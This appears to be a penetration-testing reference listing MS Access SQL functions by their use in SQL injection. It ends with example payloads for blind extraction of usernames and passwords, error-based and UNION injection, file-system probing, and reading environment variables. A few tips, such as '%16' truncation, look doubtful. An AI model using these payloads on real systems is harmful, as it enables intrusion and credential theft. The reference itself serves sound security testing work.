# MS Access Functions Reference for SQL Injection

This document lists MS Access functions that can be used in SQL injection testing. Functions are categorized by their utility in SQL injection attacks.

## String Manipulation Functions

### Core String Functions
- **CHR(n)** / **Asc(n)**: Convert between ASCII and character
  - `CHR(65)` returns 'A'
  - `ASC('A')` returns 65
- **MID(string, start, length)**: Extract substring
  - `MID('abc',1,1)` returns 'a'
- **LEFT(string, n)**: Get leftmost n characters
  - `LEFT('test',2)` returns 'te'
- **RIGHT(string, n)**: Get rightmost n characters
  - `RIGHT('test',2)` returns 'st'
- **LEN(string)**: Get string length
  - `LEN('test')` returns 4
- **INSTR(string1, string2)**: Find position of string2 in string1
  - `INSTR('test','e')` returns 2
- **INSTRREV(string1, string2)**: Find position from right
- **LCase(string)**: Convert to lowercase
- **UCase(string)**: Convert to uppercase
- **TRIM(string)**: Remove leading/trailing spaces
- **LTRIM(string)**: Remove leading spaces
- **RTRIM(string)**: Remove trailing spaces
- **REPLACE(string, find, replace)**: Replace substring
- **STRREVERSE(string)**: Reverse string
- **SPLIT(string, delimiter)**: Split string into array

## Conditional Functions

### Decision Functions
- **IIF(condition, true_value, false_value)**: Inline IF
  - `IIF(1=1,'a','b')` returns 'a'
  - Essential for blind SQL injection
- **SWITCH(expr1, value1, expr2, value2, ...)**: Multiple conditions
- **CHOOSE(index, value1, value2, ...)**: Select by index

## Type Conversion Functions

- **CBool(expression)**: Convert to Boolean
- **CByte(expression)**: Convert to Byte
- **CCur(expression)**: Convert to Currency
- **CDate(expression)**: Convert to Date
- **CDbl(expression)**: Convert to Double
- **CDec(expression)**: Convert to Decimal
- **CInt(expression)**: Convert to Integer
- **CLng(expression)**: Convert to Long
- **CSng(expression)**: Convert to Single
- **CStr(expression)**: Convert to String
- **CVar(expression)**: Convert to Variant
- **VAL(string)**: Convert string to number
  - `VAL('123')` returns 123

## Mathematical Functions

- **ABS(number)**: Absolute value
- **ATN(number)**: Arctangent
- **COS(number)**: Cosine
- **EXP(number)**: Exponential
- **FIX(number)**: Integer part (toward zero)
- **INT(number)**: Integer part (toward negative infinity)
- **MOD(number1, number2)**: Modulo
- **RND()**: Random number
- **ROUND(number, decimals)**: Round number
- **SGN(number)**: Sign of number
- **SQR(number)**: Square root

## Aggregate Functions

- **AVG(field)**: Average
- **COUNT(field)**: Count
- **MAX(field)**: Maximum
- **MIN(field)**: Minimum
- **SUM(field)**: Sum
- **FIRST(field)**: First value
- **LAST(field)**: Last value

## Domain Aggregate Functions (D-Functions)

- **DAvg(expr, domain, criteria)**: Domain average
- **DCount(expr, domain, criteria)**: Domain count
- **DFirst(expr, domain, criteria)**: Domain first
- **DLast(expr, domain, criteria)**: Domain last
- **DLookup(expr, domain, criteria)**: Domain lookup
- **DMax(expr, domain, criteria)**: Domain maximum
- **DMin(expr, domain, criteria)**: Domain minimum
- **DSum(expr, domain, criteria)**: Domain sum

## Date/Time Functions

- **DATE()**: Current date
- **TIME()**: Current time
- **NOW()**: Current date/time
- **YEAR(date)**: Extract year
- **MONTH(date)**: Extract month
- **DAY(date)**: Extract day
- **HOUR(time)**: Extract hour
- **MINUTE(time)**: Extract minute
- **SECOND(time)**: Extract second
- **WEEKDAY(date)**: Day of week
- **WEEKDAYNAME(weekday)**: Day name
- **MONTHNAME(month)**: Month name
- **DATEDIFF(interval, date1, date2)**: Difference between dates
- **DATEADD(interval, number, date)**: Add to date
- **DATEPART(interval, date)**: Extract date part
- **DATESERIAL(year, month, day)**: Create date
- **DATEVALUE(string)**: Convert string to date
- **TIMESERIAL(hour, minute, second)**: Create time
- **TIMEVALUE(string)**: Convert string to time

## File System Functions

- **DIR(path)**: Directory listing
- **FILELEN(path)**: File length
- **FILEDATETIME(path)**: File date/time
- **GETATTR(path)**: Get file attributes
- **SETATTR(path, attributes)**: Set file attributes
- **MKDIR(path)**: Create directory
- **CHDIR(path)**: Change directory
- **CHDRIVE(drive)**: Change drive
- **CURDIR()**: Current directory

## System Functions

- **CURRENTUSER()**: Current user name
- **ENVIRON(variable)**: Environment variable
  - `ENVIRON('PATH')` returns PATH environment variable
- **NZ(value, default)**: Null to zero/default

## String Concatenation

- **&**: Concatenation operator
  - `'a' & 'b'` returns 'ab'
- **+**: Addition/concatenation (context-dependent)

## Logical Operators

- **AND**: Logical AND
- **OR**: Logical OR
- **NOT**: Logical NOT

## SQL Injection Usage Examples

### Blind SQL Injection
```sql
-- Extract first character
IIF((SELECT MID(LAST(username),1,1) FROM (SELECT TOP 1 username FROM users))='a',0,'no')

-- Extract string length
LEN((SELECT TOP 1 username FROM users))

-- Character-by-character extraction
MID((SELECT TOP 1 password FROM users),1,1)
MID((SELECT TOP 1 password FROM users),2,1)
```

### Error-Based SQL Injection
```sql
-- Type conversion errors
CINT('invalid')
CDATE('invalid')

-- Division by zero
1/0
```

### Union-Based SQL Injection
```sql
-- String concatenation in UNION
' UNION SELECT CHR(65)&CHR(66) FROM users
' UNION SELECT 'a'&'b' FROM users
```

### File System Enumeration
```sql
-- Directory listing
DIR('C:\\Windows\\System32')

-- File existence check
FILELEN('C:\\Windows\\System32\\cmd.exe')
```

### Environment Variable Extraction
```sql
-- Extract PATH
ENVIRON('PATH')

-- Extract USERNAME
ENVIRON('USERNAME')
```

## Notes

1. **Function Availability**: Not all functions work in SQL queries. Some are VBA-only.
2. **Case Sensitivity**: MS Access is generally case-insensitive, but function names should be uppercase.
3. **Null Byte Injection**: Use `%00` or `%16` to truncate queries.
4. **TOP/LAST**: Use `TOP n` to limit results, `LAST()` to get last row.
5. **External MDB Files**: Can query external databases using `IN 'path'` syntax.

## References

- MS Access SQL Reference
- OWASP Testing Guide - MS Access SQL Injection
- Brett Moore - Access SQL Injection (2003)




